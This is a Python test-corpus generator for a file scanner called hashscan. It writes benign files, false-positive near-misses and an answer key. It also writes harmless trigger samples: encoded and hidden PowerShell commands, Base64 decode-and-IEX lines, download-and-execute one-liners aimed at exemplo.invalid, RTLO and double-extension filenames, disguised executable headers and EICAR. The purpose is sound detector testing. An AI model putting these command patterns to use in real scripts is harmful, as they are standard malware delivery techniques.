"""Gera uma pasta de amostras para testar o hashscan.

    hashscan amostras ./teste               # ./teste/amostras (300 arquivos) + ./teste/GABARITO.csv
    hashscan amostras ./teste --eicar       # +3 arquivos EICAR
    hashscan amostras ./teste --zip         # também cria ./teste.zip

São 300 arquivos:
- 261 comuns (texto, CSV, JSON, HTML, scripts, logs...) que NÃO devem gerar alerta;
- 10 "quase-gatilhos" que parecem suspeitos mas não devem gerar alerta (teste de falso positivo);
- 29 inofensivos que disparam cada regra YARA e cada heurística.

Nada aqui é malware: os "gatilhos" só imitam o padrão que a regra procura (os
payloads Base64 só imprimem texto e os endereços usam .invalid). O resultado é
sempre o mesmo (semente fixa). Os arquivos EICAR ficam de fora por padrão porque
o antivírus do Windows costuma apagá-los.
"""

import base64
import csv
import json
import random
import shutil
import struct
from dataclasses import dataclass
from pathlib import Path

TOTAL = 300
SEMENTE = 2026

NOMES = ["Ana", "Bruno", "Carla", "Diego", "Elisa", "Felipe", "Gabriela", "Hugo", "Inês", "João",
         "Karen", "Lucas", "Marina", "Nuno", "Olívia", "Paulo", "Rita", "Sérgio", "Tânia", "Vítor"]
CLIENTES = ["Padaria Estrela", "Oficina Silva", "Clínica Vida", "Mercado Bom Preço", "Escola Aurora",
            "Studio Pilates Zen", "Auto Peças Norte", "Ótica Visão", "Doces da Vovó", "Barbearia Clássica"]
ASSUNTOS = ["orçamento", "cronograma", "reunião", "contrato", "proposta", "relatório", "atas",
            "checklist", "planejamento", "revisão", "entrega", "backup", "inventário", "pesquisa"]
FRASES = [
    "Precisamos confirmar os prazos com o cliente até sexta-feira.",
    "O valor final depende da aprovação do escopo revisado.",
    "Atualizar a planilha com os números do mês anterior.",
    "Enviar o resumo para toda a equipe antes da reunião.",
    "Pendente: validar as informações de contato cadastradas.",
    "A entrega foi concluída e aguarda o aceite formal.",
    "Registrar as decisões tomadas e os responsáveis por cada item.",
    "Comparar os três fornecedores e escolher o melhor custo-benefício.",
    "Fazer cópia de segurança dos arquivos antes da migração.",
    "Rever o texto da página inicial e ajustar as chamadas.",
]
EICAR_INICIO = bytes.fromhex("58354F2150254041505B345C505A58353428505E2937434329377D24")


@dataclass(frozen=True)
class Amostra:
    arquivo: str      # caminho relativo, com "/"
    esperado: str     # "limpo" ou o nome curto da regra/heurística
    severidade: str   # "-" quando limpo


class _Gerador:
    def __init__(self, pasta: Path):
        self.pasta = pasta
        self.rnd = random.Random(SEMENTE)
        self.itens: list[Amostra] = []

    def _gravar(self, rel: str, dados: bytes | str, esperado: str = "limpo", sev: str = "-") -> None:
        p = self.pasta / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(dados.encode("utf-8") if isinstance(dados, str) else dados)
        self.itens.append(Amostra(rel, esperado, sev))

    def _paragrafo(self, n: int = 4) -> str:
        return " ".join(self.rnd.choice(FRASES) for _ in range(n))

    # --- arquivos comuns -------------------------------------------------
    def texto(self, i):
        a = self.rnd.choice(ASSUNTOS)
        self._gravar(f"anotacoes/{a}_{i:03d}.txt",
                     f"{a.upper()} #{i}\nResponsável: {self.rnd.choice(NOMES)}\n\n"
                     f"{self._paragrafo(self.rnd.randint(3, 8))}\n")

    def markdown(self, i):
        a = self.rnd.choice(ASSUNTOS)
        itens = "\n".join(f"- [ ] {self.rnd.choice(FRASES)}" for _ in range(self.rnd.randint(3, 6)))
        self._gravar(f"projetos/{a}_{i:03d}.md",
                     f"# {a.capitalize()} {i}\n\n{self._paragrafo(3)}\n\n## Tarefas\n{itens}\n")

    def planilha(self, i):
        linhas = ["data,cliente,descricao,valor"]
        for _ in range(self.rnd.randint(15, 60)):
            linhas.append(f"2026-{self.rnd.randint(1, 11):02d}-{self.rnd.randint(1, 28):02d},"
                          f"{self.rnd.choice(CLIENTES)},{self.rnd.choice(ASSUNTOS)},"
                          f"{self.rnd.uniform(50, 4000):.2f}")
        self._gravar(f"financeiro/lancamentos_{i:03d}.csv", "\n".join(linhas) + "\n")

    def cliente_json(self, i):
        self._gravar(f"clientes/cliente_{i:03d}.json", json.dumps({
            "id": i, "nome": self.rnd.choice(CLIENTES), "contato": self.rnd.choice(NOMES),
            "plano": self.rnd.choice(["basico", "padrao", "premium"]),
            "tags": self.rnd.sample(ASSUNTOS, 3), "ativo": self.rnd.random() > 0.2},
            ensure_ascii=False, indent=2))

    def pagina(self, i):
        c = self.rnd.choice(CLIENTES)
        self._gravar(f"web/pagina_{i:03d}.html",
                     f"<!doctype html>\n<html lang=\"pt-BR\"><head><meta charset=\"utf-8\"><title>{c}</title></head>\n"
                     f"<body><h1>{c}</h1><p>{self._paragrafo(2)}</p><a href=\"contato.html\">Contato</a></body></html>\n")

    def codigo(self, i):
        if i % 2:
            self._gravar(f"scripts/util_{i:03d}.py",
                         f'"""Utilitário {i}."""\n\n\ndef somar(valores):\n    return sum(valores)\n\n\n'
                         f'if __name__ == "__main__":\n    print(somar([{i}, {i + 1}, {i + 2}]))\n')
        else:
            self._gravar(f"scripts/util_{i:03d}.js",
                         f"// Utilitário {i}\nfunction dobro(x) {{ return x * 2; }}\nconsole.log(dobro({i}));\n")

    def config(self, i):
        k = i % 3
        if k == 0:
            self._gravar(f"config/app_{i:03d}.ini", f"[geral]\nnome=app{i}\nidioma=pt-BR\n[log]\nnivel=info\n")
        elif k == 1:
            self._gravar(f"config/app_{i:03d}.yml", f"app: app{i}\nporta: {8000 + i}\nrecursos:\n  - agenda\n  - relatorios\n")
        else:
            self._gravar(f"config/app_{i:03d}.xml",
                         f"<?xml version=\"1.0\"?>\n<config><nome>app{i}</nome><porta>{8000 + i}</porta></config>\n")

    def log(self, i):
        linhas = [f"2026-11-{self.rnd.randint(1, 28):02d} {self.rnd.randint(0, 23):02d}:{self.rnd.randint(0, 59):02d} "
                  f"{self.rnd.choice(['INFO', 'INFO', 'AVISO', 'ERRO'])} {self.rnd.choice(FRASES)}"
                  for _ in range(self.rnd.randint(20, 80))]
        self._gravar(f"logs/servico_{i:03d}.log", "\n".join(sorted(linhas)) + "\n")

    def binario_comum(self, i):
        px = bytes((x * 8 + y * 3 + i) % 256 for y in range(32) for x in range(32))
        self._gravar(f"imagens/mapa_{i:03d}.pgm", b"P5\n32 32\n255\n" + px)

    # --- quase-gatilhos: parecem suspeitos, mas NÃO devem disparar --------
    def quase_gatilhos(self):
        g = self._gravar
        g("quase-gatilhos/baixar_arquivo.ps1",
          "# só baixa, não executa nada\nInvoke-WebRequest -Uri 'https://exemplo.invalid/dados.csv' -OutFile dados.csv\n")
        g("quase-gatilhos/decodificar.ps1",
          "# decodifica um texto e mostra, sem executar\n"
          "$t = [Convert]::FromBase64String('b2xhIG11bmRv')\n[Text.Encoding]::UTF8.GetString($t)\n")
        g("quase-gatilhos/ModuloExemplo.psd1",
          "@{\n  ModuleVersion = '1.0.0'\n  FunctionsToExport = @('Invoke-Expression','Invoke-WebRequest')\n"
          "  CmdletsToExport = @('Start-Process')\n}\n")
        g("quase-gatilhos/dicas_powershell.md", "# Dicas\nO alias IEX equivale a Invoke-Expression. Use com cuidado.\n")
        g("quase-gatilhos/iniciar_programa.ps1", "Start-Process notepad.exe\n")
        g("quase-gatilhos/nota.pdf.txt", "Arquivo com dupla extensão inofensiva (.txt não é executável).\n")
        g("quase-gatilhos/foto.jpg", b"\xff\xd8\xff\xe0" + bytes(range(256)) * 8)  # cabeçalho JPEG de verdade
        g("quase-gatilhos/texto_longo_normal.txt", "\n".join(self._paragrafo(5) for _ in range(120)))
        g("quase-gatilhos/dados_base64.txt", base64.b64encode(bytes(range(256)) * 3).decode() + "\n")
        g("quase-gatilhos/programa_zerado.dat", b"MZ" + bytes(2000))  # "MZ" sem cabeçalho PE

    # --- gatilhos ----------------------------------------------------------
    @staticmethod
    def _pe_falso(extra: bytes = b"") -> bytes:
        """Cabeçalho PE mínimo (só estrutura, sem código) e sem assinatura digital."""
        cab = bytearray(1024)
        cab[0:2] = b"MZ"
        struct.pack_into("<I", cab, 0x3C, 0x80)
        cab[0x80:0x84] = b"PE\0\0"
        struct.pack_into("<H", cab, 0x80 + 24, 0x20B)  # PE32+
        return bytes(cab) + extra

    def gatilhos(self, com_eicar: bool):
        g = self._gravar
        cmd = base64.b64encode("Write-Host 'amostra do hashscan'; Start-Sleep 1".encode("utf-16-le")).decode()
        for nome, corpo in [
            ("backup_diario.ps1", f"powershell.exe -NoProfile -WindowStyle Hidden -enc {cmd}\n"),
            ("atualiza.bat", f"@echo off\r\npowershell -nop -EncodedCommand {cmd}\r\n"),
            ("tarefa_agendada.txt", f"schtasks /create /tn Teste /tr \"powershell -e {cmd}\"\n"),
            ("limpeza.cmd", f"powershell.exe -ExecutionPolicy Bypass -enc {cmd}\r\n"),
        ]:
            g(f"gatilhos/powershell-codificado/{nome}", corpo, "PowerShell_Encoded_Command", "medium")

        payload = base64.b64encode(b"Write-Host 'amostra do hashscan'").decode()
        for nome, corpo in [
            ("carregar.ps1", f"$p = '{payload}'\nIEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p)))\n"),
            ("ajuda_rede.ps1", f"Invoke-Expression ([System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{payload}')))\n"),
            ("inicio.txt", f"$d=[Convert]::FromBase64String('{payload}'); iex ([Text.Encoding]::UTF8.GetString($d))\n"),
        ]:
            g(f"gatilhos/powershell-decodifica-executa/{nome}", corpo, "PowerShell_Decode_And_Execute", "medium")

        for nome, corpo in [
            ("instalador.ps1", "(New-Object Net.WebClient).DownloadString('http://exemplo.invalid/a.txt') | IEX\n"),
            ("atualizador.ps1", "Invoke-WebRequest http://exemplo.invalid/b.ps1 -OutFile b.ps1\nStart-Process powershell b.ps1\n"),
            ("baixa.bat", "certutil -urlcache -split -f http://exemplo.invalid/c.txt c.txt\r\ncmd /c type c.txt\r\n"),
            ("vbs_exemplo.vbs", "Set x = CreateObject(\"MSXML2.XMLHTTP\")\nx.Open \"GET\", \"http://exemplo.invalid/d\"\n"
                                "Set s = CreateObject(\"WScript.Shell\")\ns.Run \"notepad\"\n"),
        ]:
            g(f"gatilhos/baixa-e-executa/{nome}", corpo, "Script_Download_And_Execute", "high")

        for nome, ext in [("fatura_novembro.pdf.bat", "pdf"), ("curriculo.docx.cmd", "docx"),
                          ("planilha_vendas.xlsx.vbs", "xlsx"), ("foto_viagem.jpg.js", "jpg")]:
            g(f"gatilhos/extensao-dupla/{nome}", f"@echo off\r\nrem arquivo de teste (finge ser .{ext})\r\n",
              "Extensao_Dupla", "medium")

        for nome in ["relatorio‮txt.bat", "boleto‮fdp.cmd", "contrato‮xlsx.bat"]:
            g(f"gatilhos/rtlo/{nome}", "@echo off\r\nrem arquivo de teste com nome invertido (U+202E)\r\n",
              "Nome_Com_RTLO", "high")

        g("gatilhos/executavel-disfarcado/foto_aniversario.jpg", self._pe_falso(), "Executavel_Disfarcado", "high")
        g("gatilhos/executavel-disfarcado/contrato.pdf", self._pe_falso(), "Executavel_Disfarcado", "high")
        g("gatilhos/executavel-disfarcado/musica.mp3", b"\x7fELF" + bytes(2000), "Executavel_Disfarcado", "high")
        g("gatilhos/executavel-disfarcado/planilha.xlsx", b"\xcf\xfa\xed\xfe" + bytes(2000), "Executavel_Disfarcado", "high")

        for i in range(1, 4):
            g(f"gatilhos/executavel-empacotado/instalador_{i}.exe", self._pe_falso(self.rnd.randbytes(200_000)),
              "Executavel_Empacotado", "low")

        for nome in ["notas_importantes.txt", "contatos.csv", "diario.txt", "senhas_antigas.log"]:
            g(f"gatilhos/texto-aleatorio/{nome}", self.rnd.randbytes(12_000), "Texto_Com_Conteudo_Aleatorio", "medium")

        if com_eicar:
            eicar = EICAR_INICIO + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
            for nome in ["teste_antivirus.txt", "eicar.com", "documento_teste.txt"]:
                g(f"gatilhos/eicar/{nome}", eicar, "EICAR_Test_File", "info")


def gerar(destino: Path, com_eicar: bool = False, zip_: bool = False) -> tuple[Path, list[Amostra]]:
    """Cria <destino>/amostras/ e <destino>/GABARITO.csv. Devolve (pasta das amostras, gabarito)."""
    destino = Path(destino).resolve()
    pasta = destino / "amostras"
    if pasta.exists() and any(pasta.iterdir()):
        raise FileExistsError(f"{pasta} já existe e não está vazia")
    ger = _Gerador(pasta)
    fixos = 10 + 29
    geradores = [ger.texto, ger.markdown, ger.planilha, ger.cliente_json, ger.pagina,
                 ger.codigo, ger.config, ger.log, ger.binario_comum]
    pesos = [5, 4, 3, 3, 2, 3, 2, 2, 1]
    for i in range(1, TOTAL - fixos + 1):
        ger.rnd.choices(geradores, pesos)[0](i)
    ger.quase_gatilhos()
    ger.gatilhos(com_eicar)
    itens = sorted(ger.itens, key=lambda a: a.arquivo)
    with (destino / "GABARITO.csv").open("w", newline="", encoding="utf-8-sig") as f:
        w = csv.writer(f)
        w.writerow(["arquivo", "esperado", "severidade"])
        w.writerows((a.arquivo, a.esperado, a.severidade) for a in itens)
    if zip_:
        # O .zip fica ao lado da pasta de destino (não dentro dela) e guarda a pasta inteira.
        shutil.make_archive(str(destino), "zip", root_dir=destino.parent, base_dir=destino.name)
    return pasta, itens


def esperados(itens: list[Amostra]) -> dict[str, str]:
    """Só os arquivos que devem ser marcados: {caminho relativo: nome curto da regra}."""
    return {a.arquivo: a.esperado for a in itens if a.esperado != "limpo"}
